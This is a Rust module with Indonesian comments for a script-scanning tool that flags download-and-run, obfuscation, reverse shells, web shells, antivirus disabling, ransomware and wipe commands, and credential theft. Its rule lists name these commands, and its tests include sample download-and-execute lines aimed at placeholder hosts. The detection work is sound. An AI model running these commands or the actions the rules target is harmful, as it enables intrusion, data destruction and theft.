//! Pemeriksa skrip. Teksnya hanya dicocokkan dengan pola, tidak pernah dijalankan.

use crate::detect::Lang;
use crate::report::{Level, Report};
use crate::util::{base64, decode_text, is_public_ip, url_host, urls_in_text, utf16le};

/// Teks tersandi yang dibuka berlapis dibatasi supaya tidak berputar tanpa akhir.
const MAX_DEPTH: u8 = 3;

pub fn analyze(report: &mut Report, text: &str, lang: Lang) {
    scan(report, text, lang, "");
    let urls = urls_in_text(text, 30);
    if !urls.is_empty() {
        report.add(
            Level::Info,
            "Berisi alamat internet",
            "Alamat yang tertulis di dalam skrip. Belum tentu semuanya dibuka.",
            &urls,
        );
    }
    report.block("Pratinjau isi", text, 200);
}

/// Satu baris yang sudah disederhanakan supaya penyamaran ringan tidak lolos.
struct Line<'a> {
    number: usize,
    original: &'a str,
    norm: String,
}

struct Lines<'a>(Vec<Line<'a>>);

impl Lines<'_> {
    /// Baris-baris yang memuat salah satu pola, sebagai bukti.
    fn hits(&self, patterns: &[&str]) -> Vec<String> {
        self.matching(|l| patterns.iter().any(|p| has(l, p)))
    }

    /// Baris yang memuat semua pola sekaligus.
    fn hits_all(&self, patterns: &[&str]) -> Vec<String> {
        self.matching(|l| patterns.iter().all(|p| has(l, p)))
    }

    fn matching(&self, test: impl Fn(&str) -> bool) -> Vec<String> {
        self.0.iter().filter(|l| test(&l.norm)).take(5).map(Line::evidence).collect()
    }

    fn any(&self, patterns: &[&str]) -> bool {
        self.0.iter().any(|l| patterns.iter().any(|p| has(&l.norm, p)))
    }
}

impl Line<'_> {
    fn evidence(&self) -> String {
        let text: String = self.original.trim().chars().take(160).collect();
        format!("Baris {}: {text}", self.number)
    }
}

/// Cocokkan pola. Ujung pola yang berupa huruf harus berada di batas kata,
/// jadi "iex" tidak cocok dengan "piexif".
fn has(line: &str, pattern: &str) -> bool {
    let word = |c: Option<char>| c.is_some_and(|c| c.is_alphanumeric() || c == '_');
    let starts = word(pattern.chars().next());
    let ends = word(pattern.chars().next_back());
    line.match_indices(pattern).any(|(at, _)| {
        !(starts && word(line[..at].chars().next_back()))
            && !(ends && word(line[at + pattern.len()..].chars().next()))
    })
}

fn normalize(line: &str, lang: Lang) -> String {
    let mut s = line.to_lowercase();
    match lang {
        Lang::PowerShell => s.retain(|c| c != '`'),
        Lang::Batch => s.retain(|c| c != '^'),
        _ => {}
    }
    // Rapatkan spasi lalu sambung potongan string: 'Down'+'load' menjadi 'Download'.
    let mut s = s.split_whitespace().collect::<Vec<_>>().join(" ");
    for glue in ["'+'", "' + '", "\"+\"", "\" + \"", "\"&\"", "\" & \""] {
        if s.contains(glue) {
            s = s.replace(glue, "");
        }
    }
    s
}

fn is_comment(norm: &str, lang: Lang) -> bool {
    match lang {
        Lang::PowerShell | Lang::Python | Lang::Shell => {
            norm.starts_with('#') && !norm.starts_with("#!")
        }
        Lang::Batch => norm.starts_with("::") || norm.starts_with("rem "),
        Lang::Vbs => norm.starts_with('\'') || norm.starts_with("rem "),
        Lang::Js => norm.starts_with("//") || norm.starts_with("* "),
        Lang::Php => norm.starts_with("//") || norm.starts_with("# ") || norm.starts_with("* "),
        Lang::Hta => false,
    }
}

const DOWNLOAD: &[&str] = &[
    "downloadstring",
    "downloadfile",
    "downloaddata",
    "openread(",
    "invoke-webrequest",
    "iwr",
    "invoke-restmethod",
    "irm",
    "start-bitstransfer",
    "net.webclient",
    "net.http.httpclient",
    "curl",
    "wget",
    "bitsadmin",
    "urlcache",
    "msxml2.xmlhttp",
    "msxml2.serverxmlhttp",
    "microsoft.xmlhttp",
    "winhttp.winhttprequest",
    "urldownloadtofile",
    "urldownloadtofilea",
];

const WIN_EXEC: &[&str] = &[
    "invoke-expression",
    "iex",
    "start-process",
    "saps",
    "invoke-item",
    "assembly]::load",
    "rundll32",
    "regsvr32",
    "mshta",
    "msiexec",
    "wscript.shell",
    "shell.application",
    "shellexecute",
    "executeglobal",
    "execute(",
    "cscript",
    "win32_process",
    "createthread",
    "shell(",
    "shell \"",
];

/// Cari tanda bahaya di dalam teks skrip. `place` menerangkan asalnya kalau bukan file utama.
pub fn scan(report: &mut Report, text: &str, lang: Lang, place: &str) {
    scan_at(report, text, lang, place, 0);
}

fn scan_at(report: &mut Report, text: &str, lang: Lang, place: &str, depth: u8) {
    let suffix = if place.is_empty() { String::new() } else { format!(" ({place})") };
    let title = |t: &str| format!("{t}{suffix}");

    if text.contains("#@~^") {
        report.add(
            Level::Danger,
            title("Kode skrip sengaja disandikan"),
            "Isinya diubah supaya tidak bisa dibaca orang. Skrip yang sah jarang memerlukannya.",
            ["Penanda sandi Microsoft Script Encoder (#@~^)"],
        );
        report.limit("Kode yang disandikan dengan Script Encoder tidak bisa dibaca.");
    }

    let lines = Lines(
        text.lines()
            .enumerate()
            .map(|(i, original)| Line { number: i + 1, original, norm: normalize(original, lang) })
            .filter(|l| !l.norm.is_empty() && !is_comment(&l.norm, lang))
            .collect(),
    );

    download_and_run(report, &lines, lang, &title);
    obfuscation(report, &lines, text, lang, &title);
    fixed_rules(report, &lines, &title);

    let ips: Vec<String> = urls_in_text(text, 200)
        .into_iter()
        .filter(|u| url_host(u).is_some_and(|h| is_public_ip(&h)))
        .collect();
    if !ips.is_empty() {
        report.add(
            Level::Warning,
            title("Menghubungi alamat IP langsung"),
            "Layanan resmi biasanya memakai nama domain, bukan angka.",
            ips,
        );
    }

    if depth < MAX_DEPTH {
        for decoded in decoded_texts(text) {
            let before = report.findings.len();
            // Perintah tersandi di Batch hampir selalu PowerShell.
            let inner = if lang == Lang::Batch { Lang::PowerShell } else { lang };
            scan_at(report, &decoded, inner, "di dalam teks tersandi Base64", depth + 1);
            if report.findings.len() > before {
                let shown: String = decoded.chars().take(200).collect();
                report.add(
                    Level::Warning,
                    title("Perintah disembunyikan dalam teks tersandi"),
                    "Teks acak di dalam skrip ternyata berisi perintah lain.",
                    [format!("Setelah dibuka: {shown}")],
                );
            }
        }
    }
}

fn download_and_run(
    report: &mut Report,
    lines: &Lines,
    lang: Lang,
    title: &dyn Fn(&str) -> String,
) {
    let (download, run, level): (&[&str], Vec<&str>, Level) = match lang {
        Lang::PowerShell | Lang::Vbs | Lang::Hta => (DOWNLOAD, WIN_EXEC.to_vec(), Level::Danger),
        Lang::Batch => {
            let mut run = WIN_EXEC.to_vec();
            run.extend(["start", "call"]);
            (DOWNLOAD, run, Level::Danger)
        }
        Lang::Shell => (
            &["curl", "wget"],
            vec![
                "| sh", "| bash", "|sh", "|bash", "| sudo", "|sudo", "| python", "| python3",
                "chmod +x", "chmod u+x", "chmod a+x", "chmod 755", "chmod 777", "chmod 700",
            ],
            Level::Danger,
        ),
        // JavaScript di luar peramban (Windows Script Host) sangat khas dengan file jahat.
        Lang::Js if lines.any(&["activexobject", "wscript.createobject", "getobject("]) => {
            (DOWNLOAD, WIN_EXEC.to_vec(), Level::Danger)
        }
        Lang::Js => (
            &["fetch(", "https.get(", "http.get(", "axios.get("],
            vec!["child_process", "eval("],
            Level::Warning,
        ),
        Lang::Python => {
            // Aplikasi Python biasa pun sering punya keduanya, jadi baru dianggap
            // berbahaya kalau hasil unduhannya jelas-jelas dijalankan.
            let direct = lines.0.iter().any(|l| {
                (has(&l.norm, "exec(") || has(&l.norm, "eval("))
                    && (l.norm.contains("requests.get(") || l.norm.contains("urlopen("))
            });
            let level = if direct || lines.any(&["os.startfile("]) {
                Level::Danger
            } else {
                Level::Warning
            };
            (
                &["requests.get(", "urlopen(", "urlretrieve("],
                vec![
                    "exec(", "eval(", "os.system(", "os.startfile(", "subprocess.popen(",
                    "subprocess.run(", "subprocess.call(",
                ],
                level,
            )
        }
        Lang::Php => (
            &["curl_exec(", "file_get_contents('http", "file_get_contents(\"http"],
            vec!["eval(", "system(", "shell_exec(", "passthru(", "exec(", "proc_open("],
            Level::Warning,
        ),
    };
    let mut evidence = lines.hits(download);
    evidence.truncate(3);
    let runs = lines.hits(&run);
    if !evidence.is_empty() && !runs.is_empty() {
        for r in runs.into_iter().take(3) {
            if !evidence.contains(&r) {
                evidence.push(r);
            }
        }
        report.add(
            level,
            title("Mengunduh lalu menjalankan program"),
            "Pola ini umum dipakai untuk memasang program jahat dari internet.",
            evidence,
        );
    } else if !evidence.is_empty() && !matches!(lang, Lang::Js | Lang::Python | Lang::Php) {
        report.add(
            Level::Warning,
            title("Mengunduh sesuatu dari internet"),
            "Skrip mengambil data dari internet. Pastikan alamatnya kamu kenal.",
            evidence,
        );
    }
}

/// Kode yang dibuka dari bentuk tersandi lalu langsung dijalankan di baris yang sama.
fn decodes_and_runs(l: &str) -> bool {
    let powershell = l.contains("powershell") || l.contains("pwsh");
    let encoded_arg = ["-encodedcommand", "-encoded", "-enc", "-ec", "/enc"];
    if powershell && encoded_arg.iter().any(|p| has(l, p)) {
        return true;
    }
    if (has(l, "iex") || has(l, "invoke-expression")) && l.contains("frombase64string") {
        return true;
    }
    let php = ["base64_decode(", "gzinflate(", "gzuncompress(", "str_rot13("];
    if has(l, "eval(") && (php.iter().any(|p| l.contains(p)) || l.contains("eval(atob(")) {
        return true;
    }
    let python = ["b64decode(", "marshal.loads(", "zlib.decompress(", "fromhex("];
    if (has(l, "exec(") || has(l, "eval(")) && python.iter().any(|p| l.contains(p)) {
        return true;
    }
    let pipe = ["| sh", "| bash", "|sh", "|bash"];
    l.contains("base64 -d") && pipe.iter().any(|p| has(l, p))
}

fn obfuscation(
    report: &mut Report,
    lines: &Lines,
    text: &str,
    lang: Lang,
    title: &dyn Fn(&str) -> String,
) {
    let mut strong = lines.matching(decodes_and_runs);
    if strong.is_empty()
        && matches!(lang, Lang::PowerShell | Lang::Vbs | Lang::Hta)
        && lines.any(&["iex", "invoke-expression", "assembly]::load"])
    {
        strong = lines.hits(&["frombase64string("]);
    }
    if !strong.is_empty() {
        report.add(
            Level::Danger,
            title("Kode disamarkan lalu dijalankan"),
            "Perintah aslinya sengaja disembunyikan supaya tidak terbaca.",
            strong,
        );
        return;
    }

    let lower = text.to_lowercase();
    let count = |p: &str| lower.matches(p).count();
    let mut weak = Vec::new();
    let chars = count("chr(") + count("chrw(") + count("[char]");
    if chars >= 20 {
        weak.push(format!("Teks disusun dari {chars} kode huruf satu per satu"));
    }
    let hex_names = count("_0x");
    if hex_names >= 30 {
        weak.push(format!("{hex_names} nama variabel acak berawalan _0x"));
    }
    if lower.contains("eval(function(p,a,c,k") {
        weak.push("Kode JavaScript dibungkus dengan packer".to_string());
    }
    if lang == Lang::PowerShell && text.matches('`').count() > 40 {
        weak.push("Banyak tanda ` yang memecah kata".to_string());
    }
    if lang == Lang::Batch && text.matches('^').count() > 60 {
        weak.push("Banyak tanda ^ yang memecah kata".to_string());
    }
    let escapes = count("\\x");
    if escapes >= 200 && escapes * 12 > text.len() {
        weak.push(format!("{escapes} huruf ditulis sebagai kode heksadesimal"));
    }
    if !weak.is_empty() {
        report.add(
            Level::Warning,
            title("Kode tampak sengaja disamarkan"),
            "Bisa untuk melindungi hak cipta, tapi juga umum untuk menyembunyikan niat buruk.",
            weak,
        );
    }
}

/// Aturan yang cukup dilihat per baris: tingkat, judul, arti, dan kumpulan pola.
/// Setiap kumpulan cocok kalau semua polanya ada di baris yang sama.
type Rule = (Level, &'static str, &'static str, &'static [&'static [&'static str]]);

const REMOTE_CONTROL: (&str, &str) = (
    "Membuka jalur kendali jarak jauh",
    "Pola ini memberi orang lain akses untuk menjalankan perintah di komputermu.",
);

const RULES: &[Rule] = &[
    (
        Level::Danger,
        "Mencoba mematikan perlindungan antivirus",
        "Skrip yang wajar hampir tidak pernah perlu mematikan Windows Defender.",
        &[
            &["set-mppreference", "-disablerealtimemonitoring"],
            &["set-mppreference", "-disablebehaviormonitoring"],
            &["set-mppreference", "-disableioavprotection"],
            &["set-mppreference", "-disablescriptscanning"],
            &["add-mppreference", "-exclusionpath"],
            &["add-mppreference", "-exclusionextension"],
            &["add-mppreference", "-exclusionprocess"],
            &["disableantispyware"],
            &["stop", "windefend"],
            &["delete", "windefend"],
            &["config", "windefend", "disabled"],
            &["amsiutils"],
            &["amsiinitfailed"],
            &["amsiscanbuffer"],
            &["netsh", "advfirewall", "state off"],
        ],
    ),
    (
        Level::Danger,
        "Menghapus cadangan atau mematikan pemulihan Windows",
        "Langkah khas ransomware supaya file yang dikunci tidak bisa dipulihkan.",
        &[
            &["vssadmin", "delete", "shadows"],
            &["shadowcopy", "delete"],
            &["win32_shadowcopy", "remove"],
            &["bcdedit", "recoveryenabled", "no"],
            &["bcdedit", "ignoreallfailures"],
            &["wbadmin", "delete"],
        ],
    ),
    (
        Level::Danger,
        "Bisa menghapus seluruh isi komputer",
        "Perintah ini menghapus atau menimpa data dalam jumlah besar tanpa bertanya.",
        &[
            &["rm -rf / "],
            &["rm -rf /*"],
            &["rm -rf ~/ "],
            &["rm -rf ~/*"],
            &["--no-preserve-root"],
            &["format c:"],
            &["rd /s /q c:\\ "],
            &["rd /s /q c:\\*"],
            &["rmdir /s /q c:\\ "],
            &["del /f /s /q c:\\*"],
            &["of=/dev/sda"],
            &["of=/dev/nvme0n1"],
            &["mkfs", "/dev/sda"],
            &[":(){ :|:& };:"],
        ],
    ),
    (
        Level::Danger,
        REMOTE_CONTROL.0,
        REMOTE_CONTROL.1,
        &[
            &["/dev/tcp/"],
            &["nc -e"],
            &["ncat", "-e"],
            &["pty.spawn("],
            &["os.dup2(", "s.fileno()"],
            &["os.dup2(", "sock.fileno()"],
            &["os.dup2(", "client.fileno()"],
            &["eval($_post"],
            &["eval($_get"],
            &["eval($_request"],
            &["assert($_post"],
            &["assert($_request"],
            &["system($_get"],
            &["system($_post"],
            &["system($_request"],
            &["shell_exec($_"],
            &["passthru($_"],
            &["exec($_get"],
            &["exec($_post"],
            &["exec($_request"],
        ],
    ),
    (
        Level::Danger,
        "Mengincar sandi yang tersimpan",
        "Skrip menyebut alat atau lokasi tempat sandi peramban dan Windows disimpan.",
        &[
            &["mimikatz"],
            &["sekurlsa"],
            &["lsass", "dump"],
            &["comsvcs.dll", "minidump"],
            &["user data", "login data"],
            &["logins.json", "key4.db"],
        ],
    ),
    (
        Level::Warning,
        "Mengirim data lewat bot obrolan",
        "Alamat ini sering dipakai untuk mengirim data curian, walau ada juga yang sah.",
        &[
            &["discord.com/api/webhooks"],
            &["discordapp.com/api/webhooks"],
            &["api.telegram.org/bot"],
        ],
    ),
    (
        Level::Warning,
        "Bisa merekam ketikan",
        "Fungsi ini bisa membaca tombol yang ditekan di aplikasi lain.",
        &[
            &["getasynckeystate"],
            &["setwindowshookex"],
            &["setwindowshookexa"],
            &["setwindowshookexw"],
            &["pynput", "keyboard"],
        ],
    ),
    (
        Level::Warning,
        "Memasang diri supaya berjalan otomatis",
        "Setelah dijalankan sekali, perintahnya bisa terus hidup setiap komputer menyala.",
        &[
            &["currentversion\\run"],
            &["currentversion\\runonce"],
            &["currentversion\\\\run"],
            &["schtasks", "/create"],
            &["register-scheduledtask"],
            &["new-service"],
            &["sc create"],
            &["sc.exe create"],
            &["start menu\\programs\\startup"],
            &["specialfolders(\"startup\")"],
            &["crontab"],
            &["library/launchagents"],
            &["/etc/rc.local"],
        ],
    ),
    (
        Level::Warning,
        "Berjalan tanpa terlihat",
        "Jendelanya sengaja disembunyikan supaya kamu tidak tahu ada yang berjalan.",
        &[
            &["-windowstyle", "hidden"],
            &["-w hidden"],
            &["-win hidden"],
            &["-window hidden"],
            &["-w 1", "powershell"],
            &[".run", ", 0, false"],
            &[".run", ",0,false"],
            &[".run", ", 0, true"],
            &[".run", ",0,true"],
            &["vbhide"],
            &["sw_hide"],
        ],
    ),
    (
        Level::Warning,
        "Melewati aturan keamanan PowerShell",
        "Windows membatasi skrip dari internet, dan perintah ini mengabaikan batas itu.",
        &[
            &["-executionpolicy", "bypass"],
            &["-executionpolicy", "unrestricted"],
            &["-ep bypass"],
            &["-exec bypass"],
            &["-ex bypass"],
            &["set-executionpolicy", "bypass"],
            &["set-executionpolicy", "unrestricted"],
        ],
    ),
    (
        Level::Warning,
        "Meminta hak administrator",
        "Dengan hak administrator, skrip bisa mengubah seluruh sistem.",
        &[&["-verb runas"], &["\"runas\""], &["fodhelper"], &["eventvwr", "mscfile"]],
    ),
];

/// Pola berakhiran spasi berarti "di sini perintahnya selesai", supaya
/// `rm -rf /` tidak cocok dengan `rm -rf /tmp`.
fn ends_here(line: &str, pattern: &str) -> bool {
    line.match_indices(pattern).any(|(at, _)| {
        matches!(
            line[at + pattern.len()..].chars().next(),
            None | Some(' ' | ';' | '&' | '|' | '"' | '\'')
        )
    })
}

fn fixed_rules(report: &mut Report, lines: &Lines, title: &dyn Fn(&str) -> String) {
    for (level, name, meaning, sets) in RULES {
        let mut evidence: Vec<String> = Vec::new();
        for set in *sets {
            let found = match set {
                [one] if one.ends_with(' ') => lines.matching(|l| ends_here(l, one.trim_end())),
                _ => lines.hits_all(set),
            };
            for e in found {
                if !evidence.contains(&e) {
                    evidence.push(e);
                }
            }
        }
        if !evidence.is_empty() {
            report.add(*level, title(name), *meaning, evidence);
        }
    }
    let tcp = lines.hits(&["sockets.tcpclient"]);
    if !tcp.is_empty()
        && lines.any(&["getstream"])
        && lines.any(&["iex", "invoke-expression"])
    {
        report.add(Level::Danger, title(REMOTE_CONTROL.0), REMOTE_CONTROL.1, tcp);
    }
}

/// Buka potongan Base64 yang ternyata berisi teks.
fn decoded_texts(text: &str) -> Vec<String> {
    let bytes = text.as_bytes();
    let is_b64 = |b: u8| b.is_ascii_alphanumeric() || b == b'+' || b == b'/';
    let mut out = Vec::new();
    let mut i = 0;
    while i < bytes.len() && out.len() < 20 {
        if !is_b64(bytes[i]) {
            i += 1;
            continue;
        }
        let start = i;
        while i < bytes.len() && is_b64(bytes[i]) {
            i += 1;
        }
        if i - start < 24 {
            continue;
        }
        let end = i.min(start + 1024 * 1024);
        let Some(raw) = base64(&bytes[start..end]) else { continue };
        let zeros = raw.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        let decoded = if raw.len() >= 8 && zeros * 10 > raw.len() / 2 * 9 {
            Some(utf16le(&raw))
        } else if raw.is_ascii() {
            decode_text(&raw)
        } else {
            None
        };
        if let Some(t) = decoded.filter(|t| t.contains([' ', '\n', '('])) {
            out.push(t);
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::report::Verdict;

    fn run(text: &str, lang: Lang) -> Report {
        let mut r = Report::new("x", 1);
        scan(&mut r, text, lang, "");
        r
    }

    fn to_b64(data: &[u8]) -> String {
        const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for c in data.chunks(3) {
            let byte = |i: usize| u32::from(*c.get(i).unwrap_or(&0));
            let n = byte(0) << 16 | byte(1) << 8 | byte(2);
            for i in 0..4 {
                out.push(if i > c.len() { '=' } else { T[(n >> (18 - 6 * i) & 63) as usize] as char });
            }
        }
        out
    }

    #[test]
    fn download_and_run_is_dangerous() {
        for (text, lang) in [
            (
                "$x = I`EX (New-Object Net.WebClient).('Down'+'loadString')('http://a.example/b')",
                Lang::PowerShell,
            ),
            ("curl -o a.exe http://a.example/a.exe\r\nstart a.exe", Lang::Batch),
            ("curl -fsSL https://a.example/i.sh | bash", Lang::Shell),
            ("exec(requests.get('http://a.example').text)", Lang::Python),
        ] {
            assert_eq!(run(text, lang).verdict(), Verdict::Dangerous, "{text}");
        }
    }

    #[test]
    fn ordinary_scripts_are_quiet() {
        for (text, lang) in [
            ("import piexif\nprint('halo')", Lang::Python),
            ("# curl http://x | bash\necho halo\nrm -rf /tmp/build", Lang::Shell),
            ("@echo off\nREM start\ncopy a b", Lang::Batch),
            ("const a = document.querySelector('p');\nfetch('/api')", Lang::Js),
            ("Get-ChildItem | Sort-Object Name", Lang::PowerShell),
        ] {
            let r = run(text, lang);
            assert!(r.findings.is_empty(), "{text}: {:?}", r.findings);
        }
    }

    #[test]
    fn hidden_command_is_decoded() {
        let inner = "Register-ScheduledTask -TaskName contoh";
        let wide: Vec<u8> = inner.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let r = run(&format!("powershell -enc {}", to_b64(&wide)), Lang::Batch);
        assert!(r.findings.iter().any(|f| f.title.contains("otomatis")), "{:?}", r.findings);
        assert!(r.findings.iter().any(|f| f.title.contains("disamarkan")));
    }

    #[test]
    fn destructive_patterns_need_the_exact_target() {
        assert!(run("rm -rf /", Lang::Shell).has(Level::Danger));
        assert!(run("rm -rf /; echo", Lang::Shell).has(Level::Danger));
        assert!(!run("rm -rf /home/a/cache", Lang::Shell).has(Level::Danger));
    }

    #[test]
    fn direct_ip_is_flagged_but_local_is_not() {
        assert!(run("x = 'http://8.8.8.8/a'", Lang::Python).has(Level::Warning));
        assert!(!run("x = 'http://127.0.0.1:8000/a'", Lang::Python).has(Level::Warning));
    }

    #[test]
    fn evidence_points_to_the_line() {
        let r = run("echo a\n\ncrontab -e", Lang::Shell);
        assert_eq!(r.findings[0].evidence, ["Baris 3: crontab -e"]);
    }
}
